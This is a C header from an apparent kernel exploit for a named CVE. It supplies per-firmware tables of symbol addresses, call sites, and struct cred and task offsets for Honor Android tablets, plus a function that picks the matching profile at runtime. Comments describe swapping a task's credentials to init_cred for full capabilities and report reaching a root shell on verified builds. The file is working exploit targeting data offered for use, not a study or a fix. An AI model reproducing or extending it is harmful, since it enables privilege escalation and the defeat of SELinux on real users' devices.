/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 */

/*
 * CVE-2026-98260 kernel profiles.
 *
 * The exploit uses compile-time call-site, symbol and structure offsets.  Keep
 * one table for every supported release and select by the exact uname release
 * at runtime, so a single binary/APK can run on both YLP-W00 firmware lines.
 */
#ifndef CVE98260_KERNEL_PROFILE_H
#define CVE98260_KERNEL_PROFILE_H

#include <string.h>
#include <sys/utsname.h>

struct cve98260_profile {
    const char *release;
    const char *label;
    int verified;
    /* Boot-assigned trace event IDs.  Zero means "probe at runtime". */
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long task_site;
    unsigned long long task_low21;
    unsigned long long cred_low21;
    unsigned long long selinux_state;
    unsigned long long root_user;
    unsigned long long init_user_ns;
    unsigned long long init_groups;
    unsigned long long init_ucounts;
    /*
     * Allocator-visible object sizes (bytes_req / bytes_alloc from the
     * kmem_cache_alloc tracepoint) and the offset of uid inside struct cred.
     * Both changed between 5.15 and 6.12: k_itimer is 0x108 vs 0x100 and
     * struct cred is 0xb0 (uid at +4) vs 0xb8 (uid at +8).
     */
    unsigned long long timer_req;
    unsigned long long timer_alloc;
    unsigned long long cred_req;
    unsigned long long cred_alloc;
    unsigned cred_uid_off;
    /* 5.15+: task_struct allocation site (dup_task_struct -> kmem_cache_alloc). */
    unsigned long long task_req;
    unsigned long long task_alloc;
    /*
     * Global init_cred: full cap set and a valid LSM blob with the kernel SID.
     * Pointing task->cred/real_cred at it is the "caps" stage and the base for
     * the WysseTemp manager mode.
     */
    unsigned long long init_cred;
    unsigned long long task_cred_off;
    unsigned long long task_real_cred_off;
};

static const struct cve98260_profile cve98260_profiles[] = {
    {
        "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k",
        "YLP-W00 6.12.38 (verified)",
        1,
        318, 319, 322, 324,
        0xffffffc080d99f70ULL, 0x199f70ULL,
        0xffffffc080da63b4ULL, 0x1a63b4ULL,
        0x18a248ULL,
        0xffffffc0826663c8ULL,
        0xffffffc0824017e0ULL,
        0xffffffc082401568ULL,
        0xffffffc082402ca8ULL,
        0xffffffc082403178ULL,
        0x100ULL, 0x100ULL, 0xb8ULL, 0xc0ULL, 8,
        0x1640ULL, 0x1640ULL, 0x0ULL, 0x900ULL, 0x8f8ULL,
    },
    {
        "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
        "YLP-W00 6.12.58 (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08051a110ULL, 0x11a110ULL,
        0xffffffc0801f0d64ULL, 0x1f0d64ULL,
        0x19c474ULL,
        0xffffffc0827e7a60ULL,
        0xffffffc0825723b0ULL,
        0xffffffc082572138ULL,
        0xffffffc082573878ULL,
        0xffffffc082573d48ULL,
        0x100ULL, 0x100ULL, 0xb8ULL, 0xc0ULL, 8,
        0x1640ULL, 0x1640ULL, 0x0ULL, 0x900ULL, 0x8f8ULL,
    },
    {
        /*
         * MagicOS 11.0.0.117(SP4) OTA boot image:
         * 6.12.58-android16-6-g142ddad31e60-abogki576095858-4k.
         *
         * Runtime verified on 11.0.0.117(SP4): uid0 reached the uid-0
         * shell (ROOT_SHELL_OK) on 2026-11-22.  Call sites were read from
         * the OTA vmlinux:
         *   do_timer_create+0xa8 -> kmem_cache_alloc_noprof, ret 0x51a918
         *   copy_process+0x18c  -> kmem_cache_alloc_node_noprof, ret 0x1f06e0
         *   prepare_creds+0x28  -> kmem_cache_alloc_noprof, ret 0x1935e4
         * selinux_state and the init_* symbols did not move; trace event IDs
         * are left at 0 so the runtime probe must supply them.
         */
        "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
        "YLP-W00 6.12.58 / MagicOS 11.0.0.117(SP4) (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc08051a918ULL, 0x11a918ULL,
        0xffffffc0801f06e0ULL, 0x1f06e0ULL,
        0x1935e4ULL,
        0xffffffc0827e7a60ULL,
        0xffffffc0825723b0ULL,
        0xffffffc082572138ULL,
        0xffffffc082573878ULL,
        0xffffffc082573d48ULL,
        0x100ULL, 0x100ULL, 0xb8ULL, 0xc0ULL, 8,
        0x1640ULL, 0x1640ULL, 0x0ULL, 0x900ULL, 0x8f8ULL,
    },
    {
        /*
         * Honor Pad 10 HEY3-W09, GKI aosp_kernel-common-android13-5.15
         * branch 2025-12, build ab15936612.  Extracted from the exact CI
         * vmlinux (release string matches the device byte for byte):
         *   do_timer_create+0xa0 -> kmem_cache_alloc, ret 0x827e288
         *   prepare_creds+0x20   -> kmem_cache_alloc, ret 0x18a6dc
         *   dup_task_struct+0x34 -> kmem_cache_alloc, ret 0x81322c8
         * Layout from BTF: struct cred is 0xb0 with uid at +4; k_itimer
         * is 0x108 with the timerqueue rb node still at +0x78.  Trace
         * event IDs stay 0 so the runtime probe discovers them.
         */
        "5.15.194-android13-8-00038-g853eb7b6b965-ab15936612",
        "Honor Pad 10 HEY3-W09 5.15.194 GKI (verified)",
        1,
        0, 0, 0, 0,
        0xffffffc00827e288ULL, 0x7e288ULL,
        0xffffffc0081322c8ULL, 0x1322c8ULL,
        0x18a6dcULL,
        0xffffffc00adbad88ULL,
        0xffffffc00ab32770ULL,
        0xffffffc00acde2d0ULL,
        0xffffffc00ab33b28ULL,
        0xffffffc00ab33ff0ULL,
        0x108ULL, 0x108ULL, 0xb0ULL, 0xc0ULL, 4,
        0x1200ULL, 0x1200ULL, 0xffffffc00ac0d5d8ULL, 0x798ULL, 0x790ULL,
    },
};

static const struct cve98260_profile *cve98260_active_profile;

static const struct cve98260_profile *cve98260_profile_select(void)
{
    struct utsname u;
    size_t i;

    if (uname(&u) != 0)
        return NULL;
    for (i = 0; i < sizeof(cve98260_profiles) / sizeof(cve98260_profiles[0]); i++)
        if (!strcmp(u.release, cve98260_profiles[i].release))
            return &cve98260_profiles[i];
    return NULL;
}

#endif /* CVE98260_KERNEL_PROFILE_H */
